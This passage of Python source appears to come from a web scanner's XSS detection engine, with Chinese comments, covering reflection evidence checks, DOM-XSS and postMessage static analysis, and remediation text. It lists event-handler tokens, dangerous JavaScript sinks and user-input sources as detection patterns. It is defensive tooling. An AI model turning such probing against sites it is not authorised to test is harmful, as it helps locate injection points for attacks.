            attribute(
                result,
                inputs={"text": text, "payload": payload},
                reason="层 3：事件处理器=形态 vs 事件处理器需落在标签属性位",
                extra={"engine": "xss", "stage": "layer3"},
                sampling=RECORD_DIVERGENCE,
            )
        except Exception:  # noqa: BLE001 - Observers should never collapse the judgment
            return

    def _extract_reflected_evidence(self, text: str, payload: str) -> str:
        """证据必须定位到**本次 payload**（或其变体片段）——裸词不算证据。

        旧行为：响应里出现 alert / script / onerror 等通用词就截一段当证据
        （响应里有 script 但没有本次 payload 也照样当证据）。
        新行为：① payload 原文 / 解码意图 / 结构核心；② payload 自带的事件
        处理器形态；③ 片段级回显（用共享工具确认确实回显了 payload）——三者
        都定位不到就明说"未定位到"，绝不拿裸词凑证据。
        """
        ctx = self._locate_reflection_context(text, payload)
        prefix = f"[context={ctx}] "
        body = str(text or "")
        body_l = body.lower()

        intent = self._decode_payload_intent(payload)
        core = self._payload_core(intent)
        forms: List[str] = []
        for form in [payload, intent, core] + list(_payload_variants(payload)):
            f = str(form or "")
            if len(f) >= 3 and f not in forms:
                forms.append(f)
        for form in forms:
            idx = body_l.find(form.lower())
            if idx >= 0:
                return prefix + self._evidence_snippet(body, idx, len(form))

        payload_lower = str(payload or "").lower()
        for word in ('onerror', 'onload', 'onmouseover', 'onfocus', 'ontoggle'):
            if word in payload_lower:
                idx = body_l.find(word + '=')
                if idx >= 0:
                    return prefix + self._evidence_snippet(body, idx, len(word) + 1)

        if is_likely_reflection(body, payload):
            best = ""
            for frag in _payload_fragments(payload, 6):
                fl = str(frag or "").lower()
                if fl in body_l and fl not in self._GENERIC_EVIDENCE_TOKENS and len(fl) > len(best):
                    best = fl
            if best:
                idx = body_l.find(best)
                return prefix + self._evidence_snippet(body, idx, len(best))

        return prefix + "未在响应中定位到本次payload片段"

    @staticmethod
    def _evidence_snippet(text: str, idx: int, length: int, pad: int = 20) -> str:
        """证据片段：命中位置前后各取一点上下文。"""
        start = max(0, idx - pad)
        end = min(len(text), idx + length + pad)
        return text[start:end]
    def _has_js_execution(self, text: str, payload: str = "") -> bool:
        """JS 执行特征必须与**本次 payload** 锚定。

        旧行为：对任意响应里的通用词（onerror= / javascript: / <script> …）
        直接判 True —— 目标页面模板自带这些词时，每个参数都会报一条 JS 执行。
        新行为：① payload 必须以未被转义破坏的形态回显；② 回显里必须出现
        **本次 payload 自带**的可执行结构（token 来自 payload，不是通用词表）。
        """
        payload = str(payload or "")
        if not payload:
            return False
        body_l = str(text or "").lower()
        payload_l = payload.lower()
        state = self._payload_echo_state(text, payload)
        if state == 'neutralized':
            return False
        if state == 'structural':
            for token in self._JS_EXEC_TOKENS:
                if token in payload_l and token in body_l:
                    return True
            return False
        for token in self._HANDLER_TOKENS:
            if token in payload_l and token in body_l:
                return True
        return False
    def _extract_js_evidence(self, text: str, payload: str = "") -> str:
        """JS 执行证据片段：优先取 payload 回显附近，其次通用词兜底。"""
        body = str(text or "")
        body_l = body.lower()
        if payload:
            intent = self._decode_payload_intent(payload)
            core = self._payload_core(intent)
            for form in (payload, intent, core):
                f = str(form or "")
                if len(f) >= 3:
                    idx = body_l.find(f.lower())
                    if idx >= 0:
                        return self._evidence_snippet(body, idx, len(f))
        patterns = ['alert', 'confirm', 'prompt', 'eval', 'function', 'document.write', 'innerhtml']
        for p in patterns:
            if p in body_l:
                idx = body_l.find(p)
                if idx != -1:
                    start = max(0, idx - 20)
                    end = min(len(body), idx + 50)
                    return body[start:end]
        return "检测到JS执行特征"

    #: Per-target ceiling for the low-confidence suspected channel.
    _SUSPECTED_MAX_PER_TARGET = 1

    @staticmethod
    def _target_scope_key(url: str) -> str:
        # Target key for per-target caps: scheme-independent netloc.
        try:
            from urllib.parse import urlsplit
            parts = urlsplit(str(url or ""))
            return (parts.netloc or str(url or "")).lower()
        except Exception:  # noqa: BLE001 - malformed url falls back to raw text
            return str(url or "").lower()

    def _suspected_slot_available(self, url: str) -> bool:
        # True while this target has not spent its suspected-channel quota.
        counts = getattr(self, "_suspected_counts", None)
        if counts is None:
            counts = {}
            self._suspected_counts = counts
        key = self._target_scope_key(url)
        return int(counts.get(key, 0) or 0) < self._SUSPECTED_MAX_PER_TARGET

    def _suspected_slot_consume(self, url: str) -> None:
        counts = getattr(self, "_suspected_counts", None)
        if counts is None:
            counts = {}
            self._suspected_counts = counts
        key = self._target_scope_key(url)
        counts[key] = int(counts.get(key, 0) or 0) + 1

    def _reflection_trace(self, text: str, payload: str):
        # Locate a RAW (non-neutralized) fragment of THIS payload in the response.
        # Entity / URL / JSON-escaped echoes are neutralized bytes (see
        # _payload_echo_state) and never qualify; a merely different response
        # length is not a reflection at all.
        body = str(text or "")
        if not body or not payload:
            return None
        if self._payload_echo_state(body, payload) == "neutralized":
            return None
        body_l = body.lower()
        intent = self._decode_payload_intent(payload)
        core = self._payload_core(intent)
        candidates = []
        for form in [core, intent, payload] + list(_payload_variants(payload)):
            f = str(form or "")
            if len(f) >= 4 and f not in candidates:
                candidates.append(f)
        for form in candidates:
            idx = body_l.find(form.lower())
            if idx >= 0:
                return {
                    "fragment": form[:80],
                    "context": self._locate_reflection_context(body, form),
                    "snippet": self._evidence_snippet(body, idx, len(form)),
                }
        payload_lower = str(payload or "").lower()
        for word in self._HANDLER_TOKENS:
            if word in payload_lower:
                idx = body_l.find(word)
                if idx >= 0:
                    return {
                        "fragment": word,
                        "context": self._locate_reflection_context(body, word),
                        "snippet": self._evidence_snippet(body, idx, len(word)),
                    }
        return None

    async def _maybe_dom_xss(self, url: str, param: str, normal_resp) -> Optional[Dict]:
        url = str(url or "").strip()
        """DOM 型 XSS 的**静态特征**探测（接线，2026-09-17）。

        背景：`detect_dom_xss` 早已实现（静态提取 `<script>`/事件处理器/`javascript:`
        → 匹配 `DOM_XSS_PATTERNS` + 危险函数 + 用户输入流），但**全项目零调用点**
        —— 属"已实现但悬空"的能力，DOM 型 XSS 长期零覆盖。

        接线策略（三条保守约束）：
        ① 只在**反射型未命中之后**尝试：有真反射的结论更强，不必再叠加静态特征；
        ② **同一 URL 只分析一次**（`_dom_checked` 缓存）：一个页面 N 个参数的静态特征
           结论完全相同，重复分析纯浪费；
        ③ **严重度压到 Medium 且 confidence=low**：静态匹配无法区分"危险 sink 确实
           接了外部输入"与"代码里恰好有个 eval"——真正的实锤要靠浏览器验证
           （`_verify_xss_browser`，但它需要具体 payload 触发），故这里只作线索上报。
        """
        try:
            if not settings.xss_dom_static_scan:
                return None
            _seen = getattr(self, "_dom_checked", None)
            if _seen is None:
                _seen = set()
                self._dom_checked = _seen
            _key = str(url or "")
            if not _key or _key in _seen:
                return None
            _seen.add(_key)
            if not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
                return None
            try:
                _ct = str((normal_resp[2] or {}).get("Content-Type", "") or "")
            except Exception:  # noqa: BLE001 - XSS detection fault tolerance: Skip this payload on single request exception, do not interrupt the criterion
                _ct = ""
            _html = str(normal_resp[1] or "")
            if _ct and "html" not in _ct.lower():
                return None
            if len(_html) < 200 and not _looks_like_html_document(_html):
                return None
            hits = await self.detect_dom_xss(url, _html, None)
        except Exception as exc:  # noqa: BLE001 - XSS detection fault tolerance: Skip this payload on single request exception, do not interrupt the criterion
            logger.debug(f"suppressed exception (engine audit): {exc}")
            return None
        if not hits:
            return None
        f = dict(hits[0])
        f["parameter"] = ""
        f["severity"] = "Medium"
        f["confidence"] = "low"
        f["evidence"] = (
            f"{f.get('evidence', '')}（**静态特征**：页面 JS 中存在危险 sink 与用户输入流的"
            f"组合迹象；未经浏览器验证，需人工复核是否真能被外部输入触发）"
        )
        f["remediation"] = (
            "① 不要把 location/hash/Storage 等可控来源直接写入 innerHTML / document.write / eval；"
            "② 需要富文本时使用白名单净化（DOMPurify）；③ 用 Trusted Types + CSP 从平台侧封堵 DOM sink。"
        )
        return f

    _MSG_LISTEN_RE = re.compile(
        r"addEventListener\s*\(\s*['\"]message['\"]|\.onmessage\s*=", re.I
    )
    # See docs/records/incidents/2026-09-17-postmessage-zero-coverage.md - Origin validation in three forms must not be missing to avoid misjudgment: ① `e.origin.indexOf('...')` (attribute access, the regex in the initial version missed this) ② `e.origin === '...'` / `!==` ③ `'...' === e.origin`. Variable names are not restricted (`evt.origin` can vary), but 'origin' must be immediately followed by `.method` or a comparison operator - otherwise, `location.origin` (read value, not validation) would be incorrectly judged as 'checked'.
    _ORIGIN_CHECK_RE = re.compile(
        r"origin\s*\.\s*(?:indexOf|includes|startsWith|test|match|search)"
        r"|origin\s*(?:===?|!==?)"
        r"|(?:===?|!==?)\s*['\"]https?://",
        re.I,
    )
    _MSG_SINK_RE = re.compile(
        r"innerHTML|outerHTML|document\.write|eval\s*\(|insertAdjacentHTML|"
        r"location\s*=|\.src\s*=",
        re.I,
    )

    def _has_unsafe_postmessage(self, js_code: str) -> bool:
        """postMessage 是否构成可利用缺陷（三连判定，缺一不报）。

        ① 存在 message 事件监听；
        ② **看不到任何 `event.origin` 校验**（有校验 → 视为安全实现，不报）；
        ③ `event.data` 能流入危险 sink（innerHTML / document.write / eval /
           insertAdjacentHTML / location 赋值 / .src 赋值）。

        为什么必须组合判定：仅凭 `addEventListener('message', ...)` 报关，
        会把大量**合法**跨窗口通信误报成漏洞 —— 这是这类检测最主要的误报源。
        静态分析仍无法证明"攻击者一定能触达该窗口"，故本项只作线索，
        由 `_maybe_dom_xss` 统一降级为 Medium + confidence=low 并注明需人工复核。
        """
        if not self._MSG_LISTEN_RE.search(js_code):
            return False
        if self._ORIGIN_CHECK_RE.search(js_code):
            return False
        return bool(self._MSG_SINK_RE.search(js_code))

    async def detect_dom_xss(
        self,
        url: str,
        html_content: str,
        session
    ) -> List[Dict]:
        url = str(url or "").strip()
        findings = []
        if not html_content:
            return findings

        js_code = self._extract_js_from_html(html_content)
        if not js_code:
            return findings

        for pattern in self.DOM_XSS_PATTERNS:
            matches = re.findall(pattern, js_code, re.I)
            if matches:
                findings.append({
                    'url': url,
                    'type': 'XSS-DOM型(dom_xss)',
                    'engine_confidence': '中',
                    'evidence': f"检测到 DOM XSS 特征: {pattern}",
                    'matches': matches[:3],
                    'severity': 'High',
                    'suggestion': '建议手动审查 JS 代码中用户输入的使用方式'
                })

        if self._has_unsafe_postmessage(js_code):
            findings.append({
                'url': url,
                'type': 'XSS-DOM型(postMessage未校验origin|dom_xss)',
                'engine_confidence': '中',
                'evidence': (
                    "存在 message 事件监听，且未见 event.origin 校验，"
                    "事件数据可流入 innerHTML/document.write/eval 等危险 sink"
                ),
                'severity': 'High',
                'suggestion': (
                    '在 message 处理函数中校验 event.origin 白名单，'
                    '并避免把 event.data 直接写入 HTML 或交给 eval'
                ),
            })

        dangerous_funcs = [
            'eval', 'setTimeout', 'setInterval', 'Function',
            'document.write', 'document.writeln', 'innerHTML',
            'outerHTML', 'insertAdjacentHTML', 'appendChild',
            'createElement'
        ]
        for func in dangerous_funcs:
            if func in js_code:
                if self._has_user_input_flow(js_code, func):
                    findings.append({
                        'url': url,
                        'type': f'XSS-DOM型({func})/dom_xss',
                        'engine_confidence': '高',
                        'evidence': f"危险函数 {func}() 可能接收用户输入",
                        'severity': 'High'
                    })

        return findings

    def _extract_js_from_html(self, html: str) -> str:
        js_parts = []
        script_pattern = r'<script[^>]*>(.*?)</script>'
        matches = re.findall(script_pattern, html, re.DOTALL | re.I)
        js_parts.extend(matches)

        event_pattern = r'on[a-z]+\s*=\s*["\']([^"\']+)["\']'
        matches = re.findall(event_pattern, html, re.I)
        js_parts.extend(matches)

        pseudo_pattern = r'javascript:([^"\'\s>]+)'
        matches = re.findall(pseudo_pattern, html, re.I)
        js_parts.extend(matches)

        return ' '.join(js_parts)

    def _has_user_input_flow(self, js_code: str, func: str) -> bool:
        func_calls = re.findall(rf'{func}\s*\(([^)]*)\)', js_code, re.I)
        user_input_sources = [
            r'location\.', r'document\.URL', r'document\.documentURI',
            r'location\.hash', r'location\.search', r'location\.pathname',
            r'window\.name', r'document\.referrer', r'document\.cookie',
            r'localStorage\.', r'sessionStorage\.',
            r'getElementById', r'getElementsBy', r'querySelector',
            r'\.value', r'\.innerHTML', r'\.outerHTML',
            r'\.textContent', r'\.innerText',
        ]
        for call in func_calls:
            for source in user_input_sources:
                if re.search(source, call, re.I):
                    return True
        return False


def _handler_in_tag_position(text_lower: str, word: str) -> bool:
    """`word + '='` 是否出现在某个 HTML 标签的属性位（`<` 之后、`>` 之前）。

    与 `_locate_reflection_context` 的 attr 判据同构：取命中位置之前的最后一个
    `<` 与 `>`，只有 `<` 更靠后（说明还在标签内部）才算属性位。找不到 `<`
    一律不算——纯文本节点里的 `onerror=` 不会执行。
    """
    needle = word + '='
    start = 0
    while True:
        idx = text_lower.find(needle, start)
        if idx < 0:
            return False
        lt = text_lower.rfind('<', 0, idx)
        gt = text_lower.rfind('>', 0, idx)
        if lt >= 0 and lt > gt:
            return True
        start = idx + 1
